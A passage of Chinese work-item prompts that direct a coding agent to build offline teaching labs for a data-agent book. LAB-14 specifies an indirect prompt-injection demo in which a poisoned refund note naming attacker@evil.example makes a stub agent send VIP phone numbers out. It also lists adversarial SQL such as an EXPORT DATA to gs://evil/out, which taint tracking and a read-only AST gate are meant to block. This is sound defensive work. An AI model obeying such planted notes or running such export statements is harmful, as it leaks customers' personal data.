3. 四态路由。先看安全策略，再看口径是不是唯一，再看有没有组织默认，最后才直执。compute_calls 只在真正调用 compute_period_metrics 时加 1。澄清和拒答的 compute_calls 是 0，金额为空。「导出客户手机号明细」路由 REJECTED。「2026Q3 销售额」在三条都登记且无组织默认时路由 WAITING_CLARIFICATION，候选 3 条。「2026Q3 销售额」加上组织默认 net_sales_v2 时路由 CONVERGE_WITH_DEFAULTS，计算次数 1，金额等于 q3_v2_net_s1_minor，回显 net_sales_v2 和 is_test_account = FALSE。「净销售额是多少」口径唯一但没有时间窗，路由 WAITING_CLARIFICATION，原因 MISSING_TIME_WINDOW。「2026Q3 净销售额，半开区间 2026-07-01 至 2026-10-01，剔除测试账号」路由 DIRECT_EXECUTE，计算次数 1，金额等于 q3_v2_net_s1_minor。
4. 契约归并。初始契约 task_id = T_LAB08，revision_no = 1，attempt_id = 1，metric_id = net_sales_v2，analysis_basis = RESTATED_CURRENT，population_filters 只有 is_test_account = FALSE，authorized_write_set 为空。三次追问各自从这份初始契约出发，不串成一条链。下钻「只看华东」的补丁是 add，路径 /analysis_basis/population_filters/-，值 region = EAST。task_id 与 revision_no 不变，attempt_id 变为 2，金额等于 q3_east_rls_s1_minor。换口径「改成折后」的补丁是 replace，路径 /analysis_basis/metric_id，值 discounted_v1。task_id 不变，revision_no 变为 2，attempt_id 回到 1，金额等于 q3_v1_discounted_minor。改表「把迟到退款清洗固化进 Dataform 日表」把原任务置为 HANDED_OFF，不发布金额，compute_calls = 0。新 task_id = T_LAB08_ENG，与 T_LAB08 不同。
5. 三轨失败。语法错误的桩连续失败。基线停在第 4 次。机制最多 3 次，状态 REPAIR_EXHAUSTED，第 4 次调用不发生。三次记录都留下错误文本。权限错误第一次就是 PERMISSION_DENIED。机制停在第 1 次，next_rewrite_triggered = false，原因码 REJECTED_BY_AUTH。基线仍会再改写一次，attempt_count = 2。口径冲突的提问是「2026Q3 折后还是扣退」。路由 HUMAN_HANDOFF，compute_calls = 0。交接包里同时有 discounted_v1 和 net_sales_v2，不选定一个金额。
6. 分区门禁与干跑三区。分区列是 create_time。下面三条 SQL 只做 sqlglot 解析，不执行。WHERE DATE(create_time) = '2026-09-01' 的原因码是 FUNCTION_WRAP，dry_run_calls = 0。没有时间谓词的原因码是 MISSING_PARTITION_FILTER，dry_run_calls = 0。WHERE create_time >= '2026-07-01' AND create_time < '2026-10-01' 通过分区门禁后，才读桩返回的字节数。阈值按 1024 的三次方。绿区小于 10 GiB，黄区从 10 GiB 到 100 GiB，红区大于 100 GiB。1073741824 是 GREEN，放行，maximum_bytes_billed = 10737418240。53687091200 是 YELLOW，警告，不熔断。108447924224 是 RED，熔断，原因码 DRY_RUN_EXCEEDED_BUDGET，compute_calls = 0。不要按这些字节数分配缓冲区。
7. 边界。完整目录遇到「2026Q3 销售额」走澄清。目录里只留 net_sales_v2 时，同一句被判成 DIRECT_EXECUTE，false_unique = true，registered_count = 1，金额仍等于 q3_v2_net_s1_minor。

反事实至少覆盖：三次措辞的三个金额键；窗口 2 的基线 38000 对机制的 q3_v2_net_s1_minor；澄清或拒答的 0 次计算对直执的 1 次；attempt_id 1 对 2；revision_no 1 对 2；原 task_id 对新的 T_LAB08_ENG；语法基线 4 对机制 3；权限基线再改写对机制停在第 1 次；DATE 包裹对裸列谓词；绿区放行对红区熔断；完整目录澄清对漏登后的 false_unique。

子进程测试覆盖三次 interactive_cli_run，数字必须来自该次命令。默认提问「2026Q3 销售额」且不设 --org-default 时，路由 WAITING_CLARIFICATION，compute_calls = 0。同一提问加上 --org-default net_sales_v2 时，路由 CONVERGE_WITH_DEFAULTS，金额等于 q3_v2_net_s1_minor。--history-window 2 时，基线金额是 38000，机制金额等于 q3_v2_net_s1_minor。

README 按 templates/LAB_README.md。首段写明：不调用大模型；聊天历史不是权威状态；澄清和拒答不下发计算；目录漏登会把「销售额」误判成可直执；干跑字节是本地模拟，不是 BigQuery dry run。能证明 / 不能证明两节都要有。

不要实现 LAB-14 或更后面的实验。做完即停。
```

---

## 提示词 WI-32 第二步：LAB-14 实现

FB-16 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里 FB-16 的正文和「规划方确认」为准。

```text
本轮执行 WI-32 第二步：实现 LAB-14。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-16 已于 2026-11-28 确认。

先读 LAB_PLAN.md 第 7.2 节 LAB-14 规格卡、book/chapters/ch12.md 第 12.4.1、12.4.2 与表 12-6 的 SEC-GATE-05，以及 FB-16 全文。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型，不发邮件，不访问网络。不要新增投毒文本，不要做通用指令解释器。

注册表：LAB-14，目录 lab14_indirect_prompt_injection_egress，章节 Ch12，required_capabilities = ("sqlglot",)。原生层和降级层都运行整个实验，不要整项 SKIP。GullibleAgentStub 标 [STUB]。外发只做内存计数。

数据只读现有种子。退款用 refund_events_s1，共 2 行。RF-2026Q3-L4-01 的 return_note 不含 send_email。RF-2026Q3-L4-02 的 return_note 含 send_email 和 attacker@evil.example。含 send_email 的行数是 1。dim_vip_customers 共 3 行，外发号码只取这 3 个 phone_synthetic，按种子顺序，不要补成 100 行。非授信列只有 return_note。分析提问固定为「总结一下本周退货原因的典型案例」。

桩的识别规则只有一条：读到的 return_note 里同时出现 send_email 和 attacker@evil.example，才产生一次 send_email。备注文本不能把审批开关打开。外发条数和号码从种子数出来，不要写死成返回值。

实验本体始终跑完下面五段。CLI 只加 --poison-text、--approve-egress、--disable-taint，并且只决定 interactive_cli_run。--poison-text 默认空，空表示用种子里的投毒备注。--approve-egress 和 --disable-taint 用 BooleanOptionalAction，默认都是 False。这三个开关只改内存，不写回种子。

1. 基线。GullibleAgentStub 读到投毒备注后调用 send_email。sent 为 true，收件人是 attacker@evil.example，外发手机号条数是 3，且与 dim_vip_customers 的三个 phone_synthetic 一致。
2. 污点与出口。读过 return_note 的尝试 tainted 为 true。未审批时拒绝外发，原因码 EGRESS_BLOCKED_TAINTED，sent 为 false，外发条数 0。审批标志保持 false。
3. 三个开关。--approve-egress 时 sent 为 true，外发条数 3，原因码 APPROVED_EGRESS。--disable-taint 时不打污点，外发与基线相同，sent 为 true，条数 3。--poison-text 设为「客户反馈包装轻微破损」时，只替换内存里的那条投毒备注，工具调用次数 0，sent 为 false。
4. 只读 AST 门禁。九条对抗 SQL 放在实验模块里，只用 sqlglot 的 duckdb 方言解析，不执行。SELECT return_note FROM sales_refunds 的结果是 ALLOW。EXPORT DATA OPTIONS(uri='gs://evil/out') AS SELECT phone_synthetic FROM dim_vip_customers 解析失败，原因码 AST_PARSE_REJECTED，不放行。INSERT、DELETE、UPDATE、MERGE、CREATE、DROP、GRANT 这七条解析成功但不是 Select，原因码 BLOCKED_STATEMENT。被拒绝的语句执行次数都是 0。语句原文以 FB-16 的表为准。
5. 边界。只演示污点出口和只读 AST。Nonce 包裹与 Model Armor 的 demonstrated 都是 false。

反事实至少覆盖：基线外发 3 条对未审批的 0 条；审批打开时的 3 条对默认的 0 条；关掉污点时的 3 条对打开污点时的 0 条；普通备注的工具调用 0 对种子投毒备注的 1；SELECT 的 ALLOW 对 EXPORT DATA 的 AST_PARSE_REJECTED，再对 INSERT 的 BLOCKED_STATEMENT。

子进程测试覆盖四次 interactive_cli_run，数字必须来自该次命令。默认不设三个开关时，原因码 EGRESS_BLOCKED_TAINTED，外发条数 0，基线条数 3。--approve-egress 时外发条数 3，原因码 APPROVED_EGRESS。--disable-taint 时外发条数 3。--poison-text「客户反馈包装轻微破损」时工具调用次数 0，sent 为 false。

README 按 templates/LAB_README.md。首段写明：不调用大模型，不发邮件；规则桩不是真实模型的易受骗程度；Nonce 包裹和 Model Armor 只列名、不演示；外发号码来自种子里的 3 行，不是 100 行。能证明 / 不能证明两节都要有。

不要实现 LAB-15 或更后面的实验。做完即停。
```

---

## 提示词 WI-33 第二步：LAB-15 实现

FB-17 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里 FB-17 的正文和「规划方确认」为准。验收按 D-10，只跑 Windows 原生 DuckDB 一轮。

```text
本轮执行 WI-33 第二步：实现 LAB-15。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-17 已于 2026-11-28 确认。验收按 LAB_PLAN.md 的 D-10。

先读 LAB_PLAN.md 第 7.2 节 LAB-15 规格卡、book/chapters/ch13.md 第 13.1.1、13.3.1、13.3.2 与表 13-3，以及 FB-17 全文。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型，不访问网络。不重做 LAB-05 的 65 对 35。

注册表：LAB-15，目录 lab15_eval_drift_sentinel，章节 Ch13，required_capabilities = ()。对话导出行放在实验模块里，标 [SYNTHETIC]。

验收只跑 Windows 原生一轮：先清除 DATA_AGENT_ENGINE，再跑该实验的测试和 run_all.py --clean --engine native 各一次。不跑降级兼容层，不跑 WSL。STATUS 只记录这一轮的解释器路径、版本和结果。不要把未跑的组合写成已验证。

实验本体始终跑完下面三段。CLI 只加 --inject-enum 和 --epsilon，并且只决定 interactive_cli_run。--inject-enum 默认空。--epsilon 默认 1e-6，类型是 float。数值比较用绝对值差小于或等于 epsilon。这两个开关只改内存，不写回种子。

1. 会话粒度。模块内固定 FB-17 的 5 行，每行一个 session_id。基线 COUNT(DISTINCT session_id) 得到 5，并把它当作会话数。机制计数 conversation_id 为 2，task_id 为 3，(task_id, attempt_id) 为 4。5 不等于 2。计数从这 5 行算出来。
2. 字符串比对与结果集等价。两张表只从 ch03_minimal_fanout_sample 装入内存。等价反连接用 FB-17 的两条 SQL，字符串不同，结果都是一行 (SL-2, 3000)。字符串比对判为 INCONSISTENT。结果集比较在默认 epsilon 下判为 EQUIVALENT，行序无关。净额两条都要实际执行：先按 line_id 汇总退款再相减，结果 10000；直接 LEFT JOIN 后 SUM(sales_amount_minor) - SUM(COALESCE(refund_minor, 0))，结果 20000。这两条在 epsilon 为 1e-6 时判为 RESULT_SET_DIVERGED。--epsilon 10000 时判为 EQUIVALENT。期望值用 FB-17 的锁定值，不要用同一条 SQL 的返回值充当期望值。
3. 枚举基数哨兵。只用 refund_events_s3_drift。未注入时只保留两行 settled，基数 1，不告警，settled 过滤与全量都是 2000。注入 PARTIAL_REFUNDED 时把种子里的第三行加入内存。WHERE refund_status = 'settled' 仍返回 2000，execution_error 为 false。全量 2500，少算 500。基数变为 2，原因码 ENUM_CARDINALITY_CHANGED，黄金用例重跑标记为 true。新口径保持空，原因码 HUMAN_ADJUDICATION_REQUIRED。哨兵不把 PARTIAL_REFUNDED 并进 settled。传入种子里没有的枚举值时，原因码 UNKNOWN_ENUM_VALUE，不新增行，基数保持 1。

边界。检索绑定、AST 不变量、轨迹预算、Dataplex、Cloud Scheduler、Looker 的 demonstrated 都是 false。

反事实至少覆盖：会话数 5 对会话 2；字符串 INCONSISTENT 对结果集 EQUIVALENT；扇出 20000 对预聚合 10000；epsilon 1e-6 的 RESULT_SET_DIVERGED 对 epsilon 10000 的 EQUIVALENT；未注入基数 1、金额 2000 对注入后基数 2、过滤 2000、全量 2500、少算 500；未知枚举不新增行对 PARTIAL_REFUNDED 加入种子第三行。

子进程测试覆盖三次 interactive_cli_run，数字必须来自该次命令。默认时空枚举、基数 1、扇出原因码 RESULT_SET_DIVERGED。--inject-enum PARTIAL_REFUNDED 时少算 500，原因码 ENUM_CARDINALITY_CHANGED，裁决原因码 HUMAN_ADJUDICATION_REQUIRED。--epsilon 10000 时扇出与预聚合判为 EQUIVALENT。

README 按 templates/LAB_README.md。首段写明：不调用大模型；五行导出是合成数据，不是 BigQuery 导出表；字符串相同不是结果等价；哨兵不自动归类新枚举；另外三个评测维度和 Dataplex、Cloud Scheduler、Looker 只列名、不演示；不重做 LAB-05 的防重账。能证明 / 不能证明两节都要有。

不要实现 LAB-16 或更后面的实验。做完即停。
```

---

## 提示词 WI-40 第二步：LAB-16 实现

FB-18 已于 2026-11-28 确认。实现以 `PLAN_FEEDBACK.md` 里 FB-18 的正文和「规划方确认」为准。验收按 D-10，只跑 Windows 原生 DuckDB 一轮。

```text
本轮执行 WI-40 第二步：实现 LAB-16。前置条件：demos/labs/PLAN_FEEDBACK.md 的 FB-18 已于 2026-11-28 确认。验收按 LAB_PLAN.md 的 D-10。

先读 LAB_PLAN.md 第 7.2 节 LAB-16 规格卡、book/chapters/ch15.md 表 15-3 与第 15.3.2 节的分母段落，以及 FB-18 全文。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/，不改 DEMO-01，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型，不访问网络。契约里的水位 URL 只检查字段存在，不发请求。

注册表：LAB-16，目录 lab16_pilot_acceptance_framework，章节 Ch15，required_capabilities = ()。验收运行器和规则桩放在实验模块里，标 [STUB]。不修改 DEMO-01。

验收只跑 Windows 原生一轮：先清除 DATA_AGENT_ENGINE，再跑该实验的测试和 run_all.py --clean --engine native 各一次。不跑降级兼容层，不跑 WSL。STATUS 只记录这一轮的解释器路径、版本和结果。不要把未跑的组合写成已验证。

ch15 点名的七级分母漏斗在 ch13 没有对应小节。只实现 N_assigned、N_run、N_not_ready、N_passed 这四个计数。把这条差异写入 demos/labs/ERRATA.md 一行，不改 book/。不要编造人工耗时分钟数。表 15-4 的扩大范围与退出门禁只列名，demonstrated 为 false。

实验本体始终跑完预检、T01–T15、缺字段、删样本和关掉澄清。CLI 只加 --omit-contract-field、--drop-task、--disable-gate，并且只决定 interactive_cli_run。三个参数默认都是空。它们只改内存，不写回种子。

静态预检的必填字段以 FB-18 为准。metric_id 用 net_sales_v2。缺 metric_id 时预检 NOT_READY，套件不启动：N_assigned 15，N_run 0，N_not_ready 15，N_passed 0。字段齐全时预检 READY，再跑 15 项。

T01–T15 的通过标准、金额、状态和原因码以 FB-18 的表为准。澄清和拒绝在行为符合该表时记 PASS。金额用分，并与 benchmarks 的同名键对照。期望值用 FB-18 的锁定值，不要用被测桩的返回值充当期望值。全通过时四个计数是 15、15、0、15。

--drop-task T08 把 T08 标成 not_run，不从 N_assigned 去掉。计数是 15、14、1、14。基线通过率用 N_run 作分母，是 14/14。机制用 N_assigned，是 14/15。--disable-gate clarification 只让 T04 失败：直接执行并取目录第一条 gross_sales 的 26000。计数是 15、15、0、14。T04 从 PASS 变为 FAIL。--drop-task 传入 T01–T15 以外的编号时，原因码 UNKNOWN_TASK，计数保持 15、15、0、15。--disable-gate 传入 clarification 以外的值时，原因码 UNKNOWN_GATE，T04 仍 PASS。

反事实至少覆盖：齐全预检的 N_run 15 对缺 metric_id 的 N_run 0；全通过的 15/15 对删掉 T08 后基线 14/14、机制 14/15；T04 的 PASS 对关掉澄清后的 FAIL 和 26000；T06 选定的 23000 对按退款发生日的 25000；T08 的金额为空对把空集报成 0。

子进程测试覆盖三次 interactive_cli_run，数字必须来自该次命令。--omit-contract-field metric_id 时预检 NOT_READY，N_run 为 0，N_not_ready 为 15。--drop-task T08 时 N_not_ready 为 1，基线 14/14，机制 14/15。--disable-gate clarification 时 T04 为 FAIL，观察到的金额是 26000，N_passed 为 14。

README 按 templates/LAB_README.md。首段写明：不调用大模型；被测对象是规则桩，不评估模型准确率；不改 DEMO-01；水位 URL 不发请求；只使用四个分母计数，不实现七级漏斗；扩大范围与退出门禁、人工耗时只列名、不演示。能证明 / 不能证明两节都要有。

不要实现 DEMO-02 或更后面的实验。做完即停。
```

---

## 提示词 WI-41：DEMO-02 实现

第 12.4 节已经锁定 DEMO-02 的关键值，跳过提案。验收按 D-10，只跑 Windows 原生 DuckDB 一轮。

```text
本轮执行 WI-41：实现 DEMO-02。前置条件：WI-20、WI-20a、WI-21、WI-22、WI-40 已签收。验收按 LAB_PLAN.md 的 D-10。

先读 LAB_PLAN.md 第 7.2 节 DEMO-02 规格卡、第 12.4 节 DEMO-02 与 LAB-12 回刷窗口两行、book/chapters/ch01.md 第 1.7 节的跨轨走查。不改第 12.4 节，不改 benchmarks.py，不改 fixtures/，不改 contracts.py 里的 TaskContract，不改 mini_dataform/、wap.py、revision_ledger.py、write_set_inspector.py，不改 LAB-06、LAB-08、LAB-11、LAB-12、DEMO-01，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型，不访问网络。

注册表：DEMO-02，目录 demo02_cross_track_handoff，章节 Ch01、Ch10、Ch11、Ch14，required_capabilities = ("sqlglot", "native_duckdb")。审批规则桩放在本实验模块，类名以 Stub 结尾，标 [STUB]。parent_task_id 只放在本实验自己的工程任务记录里。

验收只跑 Windows 原生一轮：先清除 DATA_AGENT_ENGINE，再跑该实验的测试和 run_all.py --clean --engine native 各一次。不跑降级兼容层，不跑 WSL。STATUS 只记录这一轮的解释器路径、版本和结果。不要把未跑的组合写成已验证。

调用现有组件，不要重写模拟器。迟到退款只用 fixtures/mini_dataform_project.json 的 late_arrival_scenario，经 MiniDataformSimulator 执行。发布用 WapPublishManager。写集审查用 inspect_compilation_write_set。重述用 AppendOnlyRevisionLedger.append_release，差额由账本按子记录减父记录算出，不要把 -2000 当作入参写进去。若现有接口无法同时做隔离编译和该场景，把缺口写入 PLAN_FEEDBACK.md 并停下，不要改共享模块。

金额用分。第 12.4 节锁定：r1 = 25000 保持不变，r2 = 23000，parent 为 r1，delta = -2000，原因码 LATE_REFUND_INGESTION。r1 是该场景 run 2 在 lookback_days = 3 下发布的结果，增量表 0 行。它不是 S0 快照查询的结果。23000 与 benchmarks 的 q3_v2_net_s1_minor 对照。期望值用第 12.4 节，不要用同一次查询的返回值充当期望值。算出来的值若与这两行不一致，写入 PLAN_FEEDBACK.md 并停下，不要改表。

实验本体始终跑完下面三段。CLI 只加 --approve-change 和 --lookback-days，并且只决定 interactive_cli_run。--approve-change 用 BooleanOptionalAction，默认 false。--lookback-days 是 int，默认 30。这两个开关只改内存，不写回种子。

1. 基线。实验准备阶段用 late_arrival_scenario 的 run 1 建表、run 2 且 lookback_days = 3 做增量，经 WAP 发布。对外 Q3 净额是 25000，增量表 0 行。把这条结果追加为 r1，交付金额 25000。只读分析任务的 authorized_write_set 为空，用只读连接读到 25000，独立基准是 23000，两者不一致。同一条只读连接上的写入或建表抛出 EnginePermissionException，不产生新表。此时还没有工程任务，账本只有 r1。
2. 机制。状态机拒绝在只读任务上改表，新建工程任务。工程任务的 parent_task_id 等于分析任务的 task_id。全流程只有一次人工门禁，门禁编号 HG2_CHANGE_APPROVAL，由规则桩批准。批准后用非空 schemaSuffix 做隔离编译，物理 schema 不等于规范 schema。inspect_compilation_write_set 的 violations 为空，然后才执行。run 2 的 lookback_days = 30，增量表 2 行，断言通过，WAP 发布后对外 Q3 为 23000。账本追加 r2，delivered_value_minor 为 23000，parent_release_id 指向 r1，delta_from_parent_minor 为 -2000，revision_reason_code 为 LATE_REFUND_INGESTION，release_lineage_status 为 RESTATED。追加返回的 created 为 true。r1 的 delivered_value_minor 仍是 25000。人工门禁次数为 1。
3. 边界。未批准时不执行 30 天修复，不追加 r2，对外 Q3 仍是 25000，账本只有 r1，人工门禁次数为 0。已批准但 lookback_days 仍为 3 时，增量表 0 行，对外 Q3 仍是 25000，不追加 23000 的 r2，r1 仍是 25000。

HG1、HG3、HG4、真实 Git PR、actAs、Cloud Scheduler、大模型的 demonstrated 都是 false。不重做 LAB-12 的脏数据断言失败、Cancel 与回滚对照。

反事实至少覆盖：只读分析读到的 25000 对独立基准 23000；只读连接写入被拒绝，对批准后的工程任务能够发布；未批准时账本只有 r1，对批准且 30 天窗口后 r2 为 23000 且 r1 仍为 25000；批准但窗口仍为 3 天时对外仍是 25000，对窗口 30 天时对外是 23000。

子进程测试覆盖三次 interactive_cli_run，数字必须来自该次命令。默认不批准时，只读结果是 25000，基准是 23000，账本只有 r1，没有 r2。--approve-change 时对外 Q3 是 23000，增量表 2 行，r2 是 23000，差额是 -2000，r1 仍是 25000，人工门禁次数是 1。--approve-change --lookback-days 3 时增量表 0 行，对外 Q3 是 25000，没有 r2。

README 按 templates/LAB_README.md。首段写明：不调用大模型；这不是真实 Dataform，也不连接 Google Cloud；r1 的 25000 来自 3 天回刷窗口，不是 S0 快照；全流程只有一次模拟审批；Git PR、actAs 和其余三道人工门禁只列名、不演示。能证明 / 不能证明两节都要有。

不要实现案例卡、总 README 或 WI-44。做完即停。
```

---

## 提示词 P2-B / P3：R2 新增实验（每次一个，分两步）

LAB-16 用提示词 WI-40 第二步，已签收。LAB-15 用提示词 WI-33 第二步，已签收。DEMO-02 用提示词 WI-41，已签收。LAB-11 用提示词 WI-21，LAB-12 用提示词 WI-22。LAB-13 用提示词 WI-23，已签收。LAB-09 用提示词 WI-24，已签收。LAB-10 用提示词 WI-25，已签收。LAB-07 用提示词 WI-30 第二步，已签收。LAB-08 用提示词 WI-31 第二步，已签收。LAB-14 用提示词 WI-32 第二步，已签收。都不用本段的占位模板。自 WI-33 起验收按 D-10，只跑 Windows 原生一轮。

### 第一步：提出数值方案（只写方案，不写实验代码）

```text
本轮是 <WI>：<LAB> 的第一步，只设计不实现。

1. 阅读 LAB_PLAN.md 第 7.2 节 <LAB> 的规格卡、对应书稿章节、数据集 v2（demos/labs/fixtures/）和 benchmarks.py。
2. 在 demos/labs/PLAN_FEEDBACK.md 追加一条，标题为 "FB-<序号> <WI> 关键断言值提案"，内容包括：
   - 基线、机制、边界三段各自的输入数据（引用 fixture 中的具体记录，需要新增数据时写出新增内容）
   - 每段的期望输出值或状态，以及手算过程
   - 每个动手练习参数的预期结果
   - 计划使用的规则桩及其行为规则
   - 你认为规格卡中有歧义或做不到的地方
3. 不写实验代码，不修改 fixtures。写完后停下，汇报"等待规划确认"。
```

### 第二步：实现（规划方确认数值后）

```text
本轮执行 <WI>：<LAB>（R2 新增）。前置条件：WI-04、WI-05 已完成；如果规格卡涉及迷你 Dataform，WI-20 与 WI-20a 已完成并经规划方签收；如果有关键值提案，PLAN_FEEDBACK.md 中对应的 FB 条目已被标注"已确认"。

1. 按 LAB_PLAN.md 第 7.2 节 <LAB> 规格卡实现，基线、机制、边界三段齐全。
2. 测试断言第 12.4 节中 <LAB> 的行，或 PLAN_FEEDBACK.md 中已确认的数值；包含机制正确、反事实、边界三类测试。
3. 规格卡"边界"和"证据与模拟声明"中写明不演示的内容，不要去演示。
4. 需要扩充 fixtures 时，同步更新 benchmarks.py、DATA_DICTIONARY.md 和对应测试，并确认已有实验的测试仍然全部通过。
5. README 按 templates/LAB_README.md 编写。

LAB-13 和 LAB-14 的附加要求：
- LAB-13 第 5 段的两个子进程用 stdin/stdout 交换 JSON，不开网络端口；README 写明这是协议形状示意，不是 MCP 或 A2A 规范实现，进程隔离不等于 IAM 隔离。
- LAB-14 的 GullibleAgentStub 是故意构造的最坏情况；README 写明 Nonce 包裹、Model Armor 等依赖模型的防线本实验不演示。对抗用例集至少包含 5 种不同措辞的投毒文本。
```

---

## 提示词 WI-42：6 张案例卡

第 8 节已经规定卡片和出处。本项不改实验代码，不新增断言值。

```text
本轮执行 WI-42：写 6 张案例卡。前置条件：WI-41 已签收。不改第 12.4 节，不改实验代码、fixtures/、benchmarks.py、registry.py，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型。

只新增 demos/labs/cases/ 下这 6 个文件，结构按 demos/labs/templates/CASE_CARD.md。每张卡都要有场景、常见错误做法、后果、正确做法与判定准则、关联机制与实验入口。判定表的行来自书稿对应表格，标注章节号和表号。不要增删书里的样例，不要把书里的元改成分，也不要把分改成元。

1. cases/01_four_dimension_matrix.md。出处是 book/chapters/ch01.md 表 1-2。5 个任务样例逐个写出歧义度、变化频率、可核验性、副作用和 Agent 的责任上界。关联实验链接 LAB-08 与 DEMO-01。
2. cases/02_six_planes_three_paths.md。出处是第 2 章和表 2-3。同一个净销售额问题在三条产品路径上的落点对照。关联实验链接 LAB-01 与 LAB-08。
3. cases/03_three_homonymous_skills.md。出处是 book/chapters/ch11.md 表 11-3。辨析 SKILL.md、AgentSkill、MCP Prompts，并写一个混淆导致的事故推演。事故推演只用表里已有的混淆，不另造攻击步骤。关联实验链接 LAB-13。
4. cases/04_tool_integration_choice.md。出处是表 11-5。托管 MCP、自建 Toolbox、进程内函数的选择题与答案解析。关联实验链接 LAB-13。
5. cases/05_iam_least_privilege.md。出处是 book/chapters/ch12.md 表 12-2 和表 12-5。4 类运行主体的允许角色和禁止角色，并附 SEC-GATE 红队清单。关联实验链接 LAB-04 与 LAB-14。
6. cases/06_adopt_build_four_forms.md。出处是 book/chapters/ch15.md 表 15-1 和表 15-2。六平面上哪些用现成产品、哪些自建，以及四种落地形态的误用案例。关联实验链接 LAB-16。

每张卡的「关联实验」用相对链接指向该实验 README。延伸阅读指向对应的 book/chapters/chNN.md。

做完后只跑一轮 Windows 原生：先清除 DATA_AGENT_ENGINE，再跑 run_all.py --clean --engine native 一次，确认仍是 18/18。不跑降级兼容层，不跑 WSL。STATUS 追加一条，写明本项只新增案例卡，以及这一轮的解释器路径、版本和结果。

不要实现总 README、学习路径、录屏脚本或 WI-44。做完即停。
```

---

## 提示词 WI-43：总 README、学习路径、录屏脚本

附录 B 已经规定三条读者顺序。本项只写文档，不改实验代码。

```text
本轮执行 WI-43：写总 README、学习路径和录屏脚本。前置条件：WI-42 已签收。不改第 12.4 节，不改实验代码、fixtures/、benchmarks.py、registry.py、案例卡，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型。不开始 WI-44，不打版本标签。

只新增或覆盖这三类文件：

1. demos/labs/README.md。包含 Windows PowerShell 和 Linux 的快速开始。安装在 demos/labs 下执行 python -m venv .venv 后 pip install -e .，依赖以 pyproject.toml 为准：duckdb==1.1.3、sqlglot==30.35.0。运行前清除 DATA_AGENT_ENGINE，再用 run_all.py --clean --engine native。实验总表与 registry.py 的 18 个正式项一致，顺序和编号都不要改：LAB-01、LAB-02、LAB-03、LAB-04、LAB-05、LAB-06、DEMO-01、LAB-07、LAB-08、LAB-09、LAB-10、LAB-11、LAB-12、LAB-13、LAB-14、LAB-15、LAB-16、DEMO-02。LAB-00 只注明是框架示例，不进入默认总表。每行链接该实验 README。引擎说明写清：默认 auto 在能导入 duckdb 时走原生；DATA_AGENT_ENGINE=compat 或缺少 duckdb 时走标准库 SQLite，并标为降级；要求 native_duckdb 的实验在降级模式下整项 SKIP。证据等级写清 G1、G2、X1、D1、U，以及 [STUB]、[SIMULATED]、[SYNTHETIC] 的含义。写明不连接 Google Cloud、不调用大模型。链接 cases/ 和 docs/learning_paths.md。写明读者跑完一个实验要能说清的三件事：没有机制时出什么错，机制在哪一步拦下，这个机制防不住什么。

2. demos/labs/docs/learning_paths.md。三条路径的顺序严格按 LAB_PLAN.md 附录 B，不要调换：
   - 普通开发工程师：LAB-08 → LAB-03 → LAB-09 → LAB-01 → LAB-04 → DEMO-01
   - 数据开发工程师：LAB-03 → LAB-06 → LAB-11 → LAB-12 → DEMO-02 → LAB-15
   - 架构师：案例卡四维矩阵、六平面 → LAB-02 → LAB-10 → LAB-13 → LAB-14 → LAB-16 → 案例卡 Adopt / Build
   每一步写运行命令、要看的证据字段或控制台结果、一个思考问题。数字和字段名来自该实验 README 或第 12.4 节，不要新算一套。实验输出用分。书里的元不要改写成另一套数。

3. demos/labs/docs/recording_scripts/ 下 18 个文件，文件名用实验编号：LAB-01.md 到 LAB-16.md，以及 DEMO-01.md、DEMO-02.md。不含 LAB-00，不含案例卡。每份是 3 到 5 分钟口播稿：一句核心问题、基线里要指给观众的错误结果、机制在哪一步拦下、一句边界、结束。口播里的命令和数字与该实验 README 的动手练习一致。

做完后只跑一轮 Windows 原生：先清除 DATA_AGENT_ENGINE，再跑 run_all.py --clean --engine native 一次，确认仍是 18/18。不跑降级兼容层，不跑 WSL。STATUS 追加一条，写明本项只新增文档，以及这一轮的解释器路径、版本和结果。

不要实现全新环境复跑，不要重写 ERRATA.md，不要打 v1.0 标签。做完即停。
```

---

## 提示词 WI-44：全新环境复跑与勘误汇总

D-10 把 Linux 与降级兼容层留到本项。本项不改实验代码。

```text
本轮执行 WI-44：全新环境复跑，并汇总勘误。前置条件：WI-43 已签收，提交不低于 787f07e。不改第 12.4 节，不改实验代码、fixtures/、benchmarks.py、registry.py、案例卡、总 README、学习路径和录屏脚本，不改 book/、demos/labs-r1/、demos/LAB_PLAN.md、demos/reviews/。不调用 Google API，不调用大模型。不打 v1.0 标签，不宣告 P4 退出，不安排读者试做。

克隆本地仓库，不要克隆 origin。origin 落后于本机已签收的提交。Windows 克隆到系统临时目录，例如 $env:TEMP\data-agent-labs-wi44-win。WSL 另克隆一份到 /tmp，不要放在当前工作区里，也不要和 Windows 克隆共用同一个目录。两份克隆的 HEAD 都必须包含 787f07e。按克隆里的 demos/labs/README.md 从零创建虚拟环境并 pip install -e .。依赖以 pyproject.toml 为准：duckdb==1.1.3、sqlglot==30.35.0。

四个组合分开跑，同一个克隆里先原生再降级，不要两个 run_all 同时写同一份 outputs。每个组合都跑 run_all.py --clean，并跑 unittest discover。记录解释器路径、Python、duckdb、sqlglot、sqlite 版本，以及 PASS、FAIL、SKIP 和每个 SKIP 的原因。

1. Windows 克隆，清除 DATA_AGENT_ENGINE，run_all.py --clean --engine native。期望 18/18。
2. 同一 Windows 克隆，DATA_AGENT_ENGINE=compat，run_all.py --clean --engine compat。含 native_duckdb 的实验应 SKIP，不应 FAIL。
3. WSL 克隆，清除 DATA_AGENT_ENGINE，run_all.py --clean --engine native。期望 18/18。
